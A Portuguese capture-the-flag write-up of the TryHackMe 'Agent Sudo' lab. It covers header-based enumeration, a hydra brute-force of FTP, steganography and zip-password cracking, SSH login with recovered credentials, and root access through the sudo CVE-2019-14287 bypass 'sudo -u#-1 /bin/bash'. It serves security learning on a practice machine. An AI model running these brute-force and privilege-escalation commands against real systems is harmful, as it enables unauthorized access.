# Agent Sudo — TryHackMe

- **Plataforma:** TryHackMe
- **Link:** https://tryhackme.com/r/room/agentsudoctf
- **Objetivo:** Invadir a máquina, escalar privilégios e encontrar as flags.
- **Data:** 18/04/2024 *(extraída do log do John the Ripper)*

---

## 1. Reconhecimento e Varredura

Ao iniciar a máquina, executei o `nmap` e encontrei as seguintes portas abertas:

```text
22/tcp  SSH (observação original: FTP usado na exploração na porta 21)
23/tcp  Telnet
80/tcp  HTTP
```

> _[Nota: as capturas de tela originais do Notion foram removidas neste export.]_

## 2. Enumeração HTTP (`User-Agent`)

Acessando o serviço HTTP, deparei-me com a seguinte mensagem:

> Dear agents,
>
> Use your own codename as user-agent to access the site.
>
> From, Agent R

Pesquisando sobre `User-Agent`, entendi que é o cabeçalho utilizado para identificar o cliente/dispositivo que acessa o site. Usando uma extensão do Firefox (*User-Agent Switcher*), testei as letras em ordem: `A` (sem sucesso), `B` (sem sucesso) e, em `C`, obtive a mensagem:

> Attention chris,
>
> Do you still remember our deal? Please tell agent J about the stuff ASAP. Also, change your god damn password, it is weak!
>
> From, Agent R

*(Também é possível fazer isso via terminal com `curl -A "<user-agent>" -L <url>`.)*

## 3. Acesso ao FTP e Esteganografia

Com o nome de usuário `chris`, executei um ataque de força bruta no FTP usando o `hydra`:

```bash
hydra -l chris -P <caminho_para_wordlist> ftp://<IP_DA_MAQUINA>
```

A senha encontrada foi `crystal`. Acessando o FTP, encontrei três arquivos:

```text
To_agentJ.txt  cute-alien.jpg  cutie.png
```

O conteúdo de `To_agentJ.txt` dizia:

> Dear agent J,
>
> All these alien like photos are fake! Agent R stored the real picture inside your directory. Your login password is somehow stored in the fake picture. It shouldn't be a problem for you.
>
> From, Agent C

Para investigar metadados e arquivos embutidos nas imagens, utilizei o `binwalk`:

```bash
binwalk cute-alien.jpg cutie.png
```

Saída relevante:

```text
DECIMAL       HEXADECIMAL     DESCRIPTION
--------------------------------------------------------------------------------
0             0x0             JPEG image data, JFIF standard 1.01

0             0x0             PNG image, 528 x 528, 8-bit colormap, non-interlaced
869           0x365           Zlib compressed data, best compression
34562         0x8702          Zip archive data, encrypted compressed size: 98, uncompressed size: 86, name: To_agentR.txt
34820         0x8804          End of Zip archive, footer length: 22
```

No arquivo `cute-alien.jpg`, tentei extrair dados escondidos com `steghide`:

```bash
steghide extract -sf cute-alien.jpg
```

Como o arquivo exigia uma senha, existem duas formas de descobri-la:

### Método pensado pelo autor

1. Extrair o conteúdo embutido em `cutie.png` com `binwalk`:

   ```bash
   binwalk -e --run-as=root cutie.png
   ```

   Arquivos extraídos:

   ```text
   365  365.zlib  8702.zip
   ```

2. Como o arquivo `8702.zip` estava protegido por senha, gerei o hash com `zip2john` e quebrei com o `john`:

   ```bash
   zip2john 8702.zip > zip.hash
   john zip.hash
   ```

   Saída:

   ```text
   alien            (8702.zip/To_agentR.txt)
   1g 0:00:00:01 DONE 2/3 (2024-04-18 11:31)
   ```

3. Extraindo o arquivo com `7z x 8702.zip` (senha `alien`), obtive `To_agentR.txt`:

   > Agent C,
   >
   > We need to send the picture to 'QXJlYTUx' as soon as possible!
   >
   > By, Agent R

4. Decodificando `QXJlYTUx` em Base64 (por exemplo, no [CyberChef](https://gchq.github.io/CyberChef/)), obtive a senha: `Area51`.

### Método alternativo (utilizado por mim)

Também é possível quebrar diretamente a senha da esteganografia com o `stegcracker` por ataque de dicionário:

```bash
stegcracker cute-alien.jpg /usr/share/wordlists/rockyou.txt
```

## 4. Acesso Inicial (SSH)

Com a senha `Area51`, extraí a mensagem escondida em `cute-alien.jpg` via `steghide`:

> Hi james,
>
> Glad you find this message. Your login password is `hackerrules!`
>
> Don't ask me why the password look cheesy, ask agent R who set this password for you.
>
> Your buddy, chris

Acessei o SSH com as credenciais `james` / `hackerrules!` e encontrei a primeira flag (além da imagem `Alien_autospy.jpg`, referência ao caso *Roswell alien autopsy*):

- **Flag de usuário:** `<FLAG_REDACTED>`

## 5. Escalação de Privilégios

Após verificar `sudo -l` e a versão do kernel (`uname -a`), pesquisei no [Exploit-DB](https://www.exploit-db.com/) e explorei a vulnerabilidade do `sudo` **CVE-2019-14287**:

```bash
sudo -u#-1 /bin/bash
```

<details>
<summary>Explicação do funcionamento do comando</summary>

1. `sudo` invoca o comando com privilégios elevados.
2. `-u#-1` especifica um ID de usuário numérico (`-1`) que, devido à falha de *parsing* em versões vulneráveis do `sudo`, é convertido em `UID 0` (`root`).
3. `/bin/bash` é então executado como `root`, contornando restrições do arquivo `sudoers` que bloqueavam apenas a execução direta como `root`.

</details>

Com a shell `root`, encontrei a flag final em `/root`:

> To Mr. hacker,
>
> Congratulations on rooting this box. This box was designed for TryHackMe. Tip: always update your machine.
>
> Your flag is `<FLAG_REDACTED>`

- **Flag de root:** `<FLAG_REDACTED>`
